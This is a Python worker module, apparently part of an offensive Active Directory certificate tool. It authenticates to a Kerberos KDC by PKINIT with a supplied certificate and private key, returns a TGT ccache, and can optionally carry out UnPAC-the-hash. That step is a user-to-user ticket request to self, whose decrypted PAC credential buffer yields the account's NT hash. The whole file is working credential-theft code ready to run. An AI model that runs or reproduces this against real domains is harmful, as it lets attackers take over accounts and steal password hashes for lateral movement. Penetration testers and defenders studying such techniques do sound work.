"""Isolated PKINIT worker: JSON payload on stdin, JSON result on stdout.

Runs the whole Kerberos exchange out of the main process, as the MS-ICPR and CA-policy workers
do. It obtains a TGT by PKINIT (RFC 4556) and, only when asked, recovers the account's NT hash by
UnPAC-the-hash: a user-to-user TGS-REQ to self whose PAC carries the PKINIT credential buffer.
"""
from __future__ import annotations

import datetime
import json
import random
import sys
from typing import Any

from impacket.dcerpc.v5.rpcrt import TypeSerialization1
from impacket.krb5 import constants
from impacket.krb5.asn1 import (
    AD_IF_RELEVANT,
    AP_REQ,
    AS_REP,
    AS_REQ,
    TGS_REP,
    TGS_REQ,
    Authenticator,
    EncASRepPart,
    EncTicketPart,
    seq_set,
    seq_set_iter,
)
from impacket.krb5.asn1 import Ticket as TicketAsn1
from impacket.krb5.ccache import CCache
from impacket.krb5.crypto import Key, _enctype_table
from impacket.krb5.kerberosv5 import KerberosError, sendReceive
from impacket.krb5.pac import (
    NTLM_SUPPLEMENTAL_CREDENTIAL,
    PAC_CREDENTIAL_DATA,
    PAC_CREDENTIAL_INFO,
    PAC_INFO_BUFFER,
    PACTYPE,
)
from impacket.krb5.types import KerberosTime, Principal, Ticket
from pyasn1.codec.der import decoder, encoder
from pyasn1.type.univ import noValue

from ce2t.codecs import pkinit

# AES256 first, then AES128 and RC4, so a KDC that refuses one still has a derivable reply key.
_ETYPES = (
    int(constants.EncryptionTypes.aes256_cts_hmac_sha1_96.value),
    int(constants.EncryptionTypes.aes128_cts_hmac_sha1_96.value),
    int(constants.EncryptionTypes.rc4_hmac.value),
)
_PA_PK_AS_REP = int(constants.PreAuthenticationDataTypes.PA_PK_AS_REP.value)
_PAC_CREDENTIAL_INFO = 2  # PAC_INFO_BUFFER ulType for the PKINIT credential buffer (MS-PAC 2.8).
_PAC_INFO_BUFFER_LEN = 16  # ulType (4) + cbBufferSize (4) + Offset (8).
# Kerberos key-usage numbers (RFC 4120 §7.5.1, MS-PAC §2.8).
_KU_AS_REP_ENCPART = 3
_KU_TGS_REP_ENCPART = 8
_KU_TGS_AUTHENTICATOR = 7
_KU_TICKET_ENCPART = 2
_KU_PAC_CREDENTIAL = 16
# NTLM_SUPPLEMENTAL_CREDENTIAL Flags, the N bit: the NT one-way function is present
# (MS-PAC 2.6.4). Without it NtPassword is sixteen zero bytes, not a hash.
_NTLM_NT_PASSWORD_PRESENT = 0x2


def obtain_credentials(payload: dict[str, Any]) -> dict[str, Any]:
    domain = payload["domain"].upper()
    kdc_host = payload["address"] or payload["dc_host"]
    client = Principal(payload["username"], type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    certificate_der = bytes.fromhex(payload["certificate"])
    private_key = pkinit.load_private_key(bytes.fromhex(payload["key"]))
    kdc_certificate_der = bytes.fromhex(payload.get("kdc_certificate") or "")

    diffie_hellman = pkinit.DiffieHellman()
    nonce = random.getrandbits(31)
    as_req, body_der = _build_as_req(client, domain, nonce)
    now = datetime.datetime.now(datetime.UTC)
    padata = pkinit.build_pa_pk_as_req(
        certificate_der, private_key, body_der, nonce, KerberosTime.to_asn1(now),
        now.microsecond, diffie_hellman,
    )
    _set_pk_padata(as_req, padata)

    reply = sendReceive(encoder.encode(as_req), domain, kdc_host)
    as_rep = decoder.decode(reply, asn1Spec=AS_REP())[0]

    # Bind the reply to our fresh nonce; authenticate it against the KDC cert when one is pinned.
    server_public = pkinit.parse_pa_pk_as_rep(
        _pk_as_rep_value(as_rep), expected_nonce=nonce, kdc_certificate_der=kdc_certificate_der
    )
    shared_secret = diffie_hellman.shared_secret(server_public)
    cipher = _enctype_table[int(as_rep["enc-part"]["etype"])]
    reply_key = Key(cipher.enctype, pkinit.octetstring2key(shared_secret, cipher.keysize))

    session_key = _session_key(as_rep, cipher, reply_key)
    ccache = CCache()
    ccache.fromTGT(reply, reply_key, reply_key)

    identity = Principal()
    identity.from_asn1(as_rep, "crealm", "cname")
    result: dict[str, Any] = {
        "authenticated": True,
        "identity": str(identity),
        "realm": str(as_rep["crealm"]),
        "ccache": ccache.getData().hex(),
        "nthash": None,
        "errors": [],
    }
    if payload.get("want_nthash"):
        # The TGT is already in hand. A failure here is the hash step's, not PKINIT's, so it is
        # reported against that step and the ticket is still returned.
        try:
            result["nthash"] = _unpac_nthash(
                reply, session_key, reply_key, client, domain, kdc_host
            )
        except KerberosError as exc:
            name = constants.ERROR_MESSAGES.get(exc.getErrorCode(), ("KDC error",))[0]
            result["errors"].append(f"UnPAC-the-hash failed: the KDC returned {name}")
        except ValueError as exc:
            # Raised by the PAC decoding below; these messages carry no key material.
            result["errors"].append(f"UnPAC-the-hash failed: {exc}")
        except Exception as exc:  # noqa: BLE001 - any other failure is reported redacted
            result["errors"].append(f"UnPAC-the-hash failed ({type(exc).__name__})")
    return result


def _build_as_req(client: Principal, domain: str, nonce: int) -> tuple[AS_REQ, bytes]:
    server = Principal(f"krbtgt/{domain}", type=constants.PrincipalNameType.NT_PRINCIPAL.value)
    as_req = AS_REQ()
    as_req["pvno"] = 5
    as_req["msg-type"] = int(constants.ApplicationTagNumbers.AS_REQ.value)
    # Build the body through the field so it carries AS-REQ's [4] tag for transmission.
    body = seq_set(as_req, "req-body")
    options = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.canonicalize.value,
    ]
    body["kdc-options"] = constants.encodeFlags(options)
    seq_set(body, "sname", server.components_to_asn1)
    seq_set(body, "cname", client.components_to_asn1)
    body["realm"] = domain
    till = datetime.datetime.now(datetime.UTC) + datetime.timedelta(days=1)
    body["till"] = KerberosTime.to_asn1(till)
    body["rtime"] = KerberosTime.to_asn1(till)
    body["nonce"] = nonce
    seq_set_iter(body, "etype", _ETYPES)

    # The PA-PK-AS-REQ paChecksum covers the bare KDC-REQ-BODY; strip the [4] wrapper that the
    # field encoding adds, whose value is exactly that SEQUENCE.
    body_der = _der_value(encoder.encode(as_req["req-body"]))
    return as_req, body_der


def _der_value(tlv: bytes) -> bytes:
    """Return the value octets of a single DER TLV (the content inside the outer tag/length)."""
    index = 1
    first = tlv[index]
    index += 1
    if first & 0x80:
        count = first & 0x7F
        length = int.from_bytes(tlv[index : index + count], "big")
        index += count
    else:
        length = first
    return tlv[index : index + length]


def _set_pk_padata(as_req: AS_REQ, padata: bytes) -> None:
    as_req["padata"] = noValue
    as_req["padata"][0] = noValue
    as_req["padata"][0]["padata-type"] = int(
        constants.PreAuthenticationDataTypes.PA_PK_AS_REQ.value
    )
    as_req["padata"][0]["padata-value"] = padata


def _pk_as_rep_value(as_rep: AS_REP) -> bytes:
    for entry in as_rep["padata"]:
        if int(entry["padata-type"]) == _PA_PK_AS_REP:
            return bytes(entry["padata-value"])
    raise ValueError("The KDC did not return a PA-PK-AS-REP; PKINIT was not accepted")


def _session_key(as_rep: AS_REP, cipher: Any, reply_key: Key) -> Key:
    plain = cipher.decrypt(reply_key, _KU_AS_REP_ENCPART, bytes(as_rep["enc-part"]["cipher"]))
    enc_part = decoder.decode(plain, asn1Spec=EncASRepPart())[0]
    return Key(int(enc_part["key"]["keytype"]), bytes(enc_part["key"]["keyvalue"]))


def _unpac_nthash(
    tgt: bytes, session_key: Key, reply_key: Key,
    client: Principal, domain: str, kdc_host: str,
) -> str:
    # A user-to-user TGS-REQ to self: the service ticket is encrypted with the TGT session key,
    # so its PAC (and the PKINIT credential buffer inside it) can be read without the account key.
    # The session key's enctype can differ from the AS reply enctype, so derive its own cipher.
    cipher = _enctype_table[session_key.enctype]
    tgs = _u2u_tgs(tgt, cipher, session_key, client, domain, kdc_host)
    ticket = decoder.decode(tgs, asn1Spec=TGS_REP())[0]["ticket"]
    plain = cipher.decrypt(session_key, _KU_TICKET_ENCPART, bytes(ticket["enc-part"]["cipher"]))
    enc_ticket = decoder.decode(plain, asn1Spec=EncTicketPart())[0]
    pac_data = _pac_from_ticket(enc_ticket)
    return _nthash_from_pac(pac_data, reply_key)


def _u2u_tgs(
    tgt: bytes, cipher: Any, session_key: Key, client: Principal, domain: str, kdc_host: str
) -> bytes:
    decoded = decoder.decode(tgt, asn1Spec=AS_REP())[0]
    ticket = Ticket()
    ticket.from_asn1(decoded["ticket"])

    authenticator = Authenticator()
    authenticator["authenticator-vno"] = 5
    authenticator["crealm"] = domain
    seq_set(authenticator, "cname", client.components_to_asn1)
    now = datetime.datetime.now(datetime.UTC)
    authenticator["cusec"] = now.microsecond
    authenticator["ctime"] = KerberosTime.to_asn1(now)
    encrypted = cipher.encrypt(
        session_key, _KU_TGS_AUTHENTICATOR, encoder.encode(authenticator), None
    )

    ap_req = AP_REQ()
    ap_req["pvno"] = 5
    ap_req["msg-type"] = int(constants.ApplicationTagNumbers.AP_REQ.value)
    ap_req["ap-options"] = constants.encodeFlags([])
    seq_set(ap_req, "ticket", ticket.to_asn1)
    ap_req["authenticator"] = noValue
    ap_req["authenticator"]["etype"] = cipher.enctype
    ap_req["authenticator"]["cipher"] = encrypted

    tgs_req = TGS_REQ()
    tgs_req["pvno"] = 5
    tgs_req["msg-type"] = int(constants.ApplicationTagNumbers.TGS_REQ.value)
    tgs_req["padata"] = noValue
    tgs_req["padata"][0] = noValue
    tgs_req["padata"][0]["padata-type"] = int(
        constants.PreAuthenticationDataTypes.PA_TGS_REQ.value
    )
    tgs_req["padata"][0]["padata-value"] = encoder.encode(ap_req)

    body = seq_set(tgs_req, "req-body")
    options = [
        constants.KDCOptions.forwardable.value,
        constants.KDCOptions.renewable.value,
        constants.KDCOptions.canonicalize.value,
        constants.KDCOptions.enc_tkt_in_skey.value,
    ]
    body["kdc-options"] = constants.encodeFlags(options)
    # sname is the client itself: the ticket is for the user, to the user.
    seq_set(body, "sname", client.components_to_asn1)
    body["realm"] = domain
    till = datetime.datetime.now(datetime.UTC) + datetime.timedelta(days=1)
    body["till"] = KerberosTime.to_asn1(till)
    body["nonce"] = random.getrandbits(31)
    # Advertise the same list as the AS-REQ. A Windows KDC answers KDC_ERR_ETYPE_NOSUPP to a
    # TGS-REQ naming only the session key's enctype, even when that is the enctype it just
    # issued. The reply is still read with the session key, whatever etype is negotiated here.
    seq_set_iter(body, "etype", _ETYPES)
    seq_set_iter(body, "additional-tickets", (ticket.to_asn1(TicketAsn1()),))

    return bytes(sendReceive(encoder.encode(tgs_req), domain, kdc_host))


def _pac_from_ticket(enc_ticket: EncTicketPart) -> bytes:
    for authorization in enc_ticket["authorization-data"]:
        if int(authorization["ad-type"]) != int(
            constants.AuthorizationDataType.AD_IF_RELEVANT.value
        ):
            continue
        relevant = decoder.decode(
            bytes(authorization["ad-data"]), asn1Spec=AD_IF_RELEVANT()
        )[0]
        for element in relevant:
            if int(element["ad-type"]) == int(
                constants.AuthorizationDataType.AD_WIN2K_PAC.value
            ):
                return bytes(element["ad-data"])
    raise ValueError("The service ticket carried no PAC")


def _nthash_from_pac(pac_data: bytes, reply_key: Key) -> str:
    pac = PACTYPE(pac_data)
    entries = pac["Buffers"]
    for _ in range(pac["cBuffers"]):
        info = PAC_INFO_BUFFER(entries)
        entries = entries[_PAC_INFO_BUFFER_LEN:]
        if info["ulType"] != _PAC_CREDENTIAL_INFO:
            continue
        # Offset counts from the start of the PACTYPE; pac["Buffers"] already drops its 8-byte
        # header, so index into it with Offset - 8.
        start = info["Offset"] - 8
        credential_info = PAC_CREDENTIAL_INFO(pac["Buffers"][start : start + info["cbBufferSize"]])
        cipher = _enctype_table[credential_info["EncryptionType"]]
        plain = cipher.decrypt(
            reply_key, _KU_PAC_CREDENTIAL, bytes(credential_info["SerializedData"])
        )
        return _nt_from_credential_data(plain)
    raise ValueError("The PAC held no PKINIT credential buffer; the KDC may not return NT hashes")


def _nt_from_credential_data(data: bytes) -> str:
    # PAC_CREDENTIAL_DATA is NDR type-serialized: strip the TypeSerialization1 header and the
    # 4-byte referent of the top-level pointer before unmarshalling (MS-PAC 2.6.1).
    header = len(TypeSerialization1(data).getData()) + 4
    credential_data = PAC_CREDENTIAL_DATA(data[header:])
    for credential in credential_data["Credentials"]:
        if credential["PackageName"] == "NTLM":
            ntlm = NTLM_SUPPLEMENTAL_CREDENTIAL(b"".join(credential["Credentials"]))
            nt_password = bytes(ntlm["NtPassword"])
            if not ntlm["Flags"] & _NTLM_NT_PASSWORD_PRESENT or nt_password == bytes(16):
                raise ValueError("The NTLM package carried no NT hash")
            return nt_password.hex()
    raise ValueError("The credential buffer held no NTLM package")


def main() -> int:
    try:
        payload = json.loads(sys.stdin.read())
        print(json.dumps(obtain_credentials(payload)))
        return 0
    except KerberosError as exc:
        # The symbolic error name is safe to surface; the message never carries key material.
        name = constants.ERROR_MESSAGES.get(exc.getErrorCode(), ("KDC error",))[0]
        print(json.dumps({"authenticated": False, "errors": [f"KDC rejected PKINIT: {name}"]}))
        # Only the AS exchange reaches here; the hash step reports itself above.
        return 0
    except Exception as exc:  # noqa: BLE001 - any failure is reported as a redacted reason
        reason = f"PKINIT failed ({type(exc).__name__})"
        print(json.dumps({"authenticated": False, "errors": [reason]}))
        return 0


if __name__ == "__main__":
    raise SystemExit(main())
